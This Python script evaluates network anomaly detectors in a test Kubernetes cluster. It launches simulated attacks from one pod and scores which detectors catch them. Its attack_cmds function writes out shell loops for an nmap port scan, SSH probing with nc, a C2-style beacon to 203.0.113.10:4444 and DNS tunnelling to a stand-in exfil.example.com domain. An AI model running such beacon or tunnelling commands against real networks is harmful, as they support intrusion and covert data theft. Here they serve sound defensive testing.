"""Live, held-out evaluation of the network detectors, with and without the learned service contract.

Protocol (fixed before the first run; no threshold is tuned on these results):
  1. learn     the contract learns from normal shop traffic (learn_ticks x 15 s)
  2. benign    normal traffic only: every alarm here is a false alarm
  3. attacks   from the 'batch' pod, one at a time, each for ATTACK_TICKS, with quiet gaps:
                 port_scan      the only type used while building the detector (development)
                 lateral_ssh    held out: TCP 22 probes to every pod
                 new_service    held out: batch calls frontend:80 and cart:8080 (it never did)
                 c2_beacon      held out: connection attempts to an outside address every 3 s
                 dns_tunnel     held out: hundreds of DNS lookups of random names
Reported per detector and per attack: caught (any alarm on batch during the window), ticks to
detect, and innocent hosts flagged (any alarm on another subject during benign + attack windows).

    python tools/contract_eval.py [--learn-ticks 20]
"""
from __future__ import annotations

import argparse
import json
import subprocess
import sys
import time
import warnings
from collections import defaultdict
from pathlib import Path

warnings.filterwarnings("ignore")
ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from kavach.adapters.hubble import HubbleFlowSource  # noqa: E402
from kavach.adapters.kubernetes import KubernetesCluster  # noqa: E402
from kavach.bootstrap import Settings, build_registry, wire_registry  # noqa: E402
from kavach.detectors.base import FlowBatch  # noqa: E402

CTX, NS, TICK = "kavach", "shop", 15.0
ATTACK_TICKS, GAP_TICKS, BENIGN_TICKS = 6, 4, 12
NETWORK = ["flow_ann", "flow_random_forest", "flow_isolation_forest", "attack_type_rules", "service_contract"]
EXISTING = ["flow_ann", "flow_random_forest", "flow_isolation_forest", "attack_type_rules"]


def kubectl(*args, timeout=60):
    return subprocess.run(["kubectl", "--context", CTX, *args], capture_output=True, text=True, timeout=timeout).stdout.strip()


def attack_cmds(redis_ip: str, pod_ips: list) -> dict:
    ips = " ".join(pod_ips)
    return {
        "port_scan": f"while true; do nmap -Pn -T4 -p 1-200 {redis_ip} >/dev/null 2>&1; sleep 3; done",
        "lateral_ssh": f"while true; do for ip in {ips}; do nc -z -w1 $ip 22; done; sleep 2; done",
        "new_service": "while true; do curl -s -m 2 -o /dev/null http://frontend/; curl -s -m 2 -o /dev/null http://cart:8080/; sleep 2; done",
        "c2_beacon": "while true; do nc -z -w2 203.0.113.10 4444; sleep 3; done",
        # no single quote inside: the command runs inside sh -c '...' (a quote here broke the first run)
        "dns_tunnel": "while true; do for i in $(seq 1 40); do nslookup $(head -c 12 /dev/urandom | od -An -tx1 | tr -d \" \\n\").exfil.example.com >/dev/null 2>&1; done; done",
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--learn-ticks", type=int, default=20)
    ap.add_argument("--benign-ticks", type=int, default=BENIGN_TICKS)
    ap.add_argument("--attacks", default="", help="comma list: run only these attacks")
    a = ap.parse_args()
    settings = Settings(detectors=NETWORK, site_calibration=str(ROOT / "models" / "site_calibration.kavach.json"))
    cluster = KubernetesCluster()
    reg = wire_registry(build_registry(settings), cluster)
    contract = reg.get("service_contract")
    contract.learn_ticks = a.learn_ticks
    flows = HubbleFlowSource([NS], context=CTX)
    flows.poll()  # drop history from before the run
    pods = json.loads(kubectl("-n", NS, "get", "pods", "-o", "json"))["items"]
    ip_of = {p["metadata"]["labels"].get("app"): p["status"].get("podIP") for p in pods}
    batch_ip, redis_ip = ip_of["batch"], ip_of["redis"]
    cmds = attack_cmds(redis_ip, [ip for ip in ip_of.values() if ip])
    if a.attacks:
        cmds = {k: v for k, v in cmds.items() if k in a.attacks.split(",")}
    assert all("'" not in v for v in cmds.values()), "an attack command must not contain a single quote"
    log = []

    def tick(phase: str) -> None:
        t0 = time.time()
        sig = reg.run(FlowBatch(flows.poll()))
        hits = defaultdict(list)
        for s in sig:
            if s.is_anomaly:
                hits[s.detector].append(s.subject.name)
        log.append({"phase": phase, "ts": t0, "hits": dict(hits)})
        print(f"  {phase:12s} {dict(hits) or 'quiet'}", flush=True)
        time.sleep(max(0.0, TICK - (time.time() - t0)))

    print(f"learning the contract: {a.learn_ticks} ticks", flush=True)
    for _ in range(a.learn_ticks):
        tick("learn")
    print(f"contract learned for {len(contract.baseline)} sources", flush=True)
    for _ in range(a.benign_ticks):
        tick("benign")
    for name, cmd in cmds.items():
        print(f"attack: {name}", flush=True)
        p = subprocess.Popen(["kubectl", "--context", CTX, "-n", NS, "exec", "deploy/batch", "--", "sh", "-c",
                              f"timeout {int(ATTACK_TICKS * TICK)} sh -c '{cmd}'"],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            for _ in range(ATTACK_TICKS):
                tick(name)
        finally:
            p.kill()
            kubectl("-n", NS, "exec", "deploy/batch", "--", "sh", "-c", "pkill -f nmap; pkill -f 'nc -z'; pkill -f nslookup; "
                    "pkill -f curl; pkill -f 'sleep'; true")
        for _ in range(GAP_TICKS):
            tick("gap")

    # ------------------------------------------------------------- score
    def caught(det_hits, window):
        for i, row in enumerate(r for r in log if r["phase"] == window):
            if batch_ip in det_hits(row):
                return i + 1
        return None

    def agreement(row, dets):  # the agreement policy: >=2 network detectors, or the rule detector alone
        votes = [d for d in dets if batch_ip in row["hits"].get(d, [])]
        return [batch_ip] if len(votes) >= 2 or "attack_type_rules" in votes else []

    columns = {d: (lambda row, d=d: row["hits"].get(d, [])) for d in NETWORK}
    columns["agreement (existing 4)"] = lambda row: agreement(row, EXISTING)
    columns["agreement + contract"] = lambda row: agreement(row, NETWORK)
    table = {}
    for col, fn in columns.items():
        res = {w: caught(fn, w) for w in cmds}
        innocent = set()
        for row in log:
            if row["phase"] in ("benign", *cmds):
                innocent |= {x for x in fn(row) if x != batch_ip}
        benign_alarms = sum(1 for row in log if row["phase"] == "benign" and fn(row))
        table[col] = {"caught": res, "innocent_hosts": sorted(innocent), "benign_ticks_with_alarm": benign_alarms}
    print(f"\n{'detector':24s} " + " ".join(f"{w:>12s}" for w in cmds) + "   innocent  benign-alarm-ticks")
    for col, r in table.items():
        cells = " ".join(f"{('tick ' + str(v)) if v else 'missed':>12s}" for v in r["caught"].values())
        print(f"{col:24s} {cells}   {len(r['innocent_hosts']):>8d}  {r['benign_ticks_with_alarm']:>4d}/{a.benign_ticks}")
    out = ROOT / "runs" / f"contract_eval_{time.strftime('%Y%m%d-%H%M%S')}.json"
    out.write_text(json.dumps({"batch_ip": batch_ip, "table": table, "log": log,
                               "protocol": {"learn_ticks": a.learn_ticks, "attack_ticks": ATTACK_TICKS, "tick_s": TICK,
                                            "development_type": "port_scan"}}, indent=1, default=str))
    print(f"wrote {out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
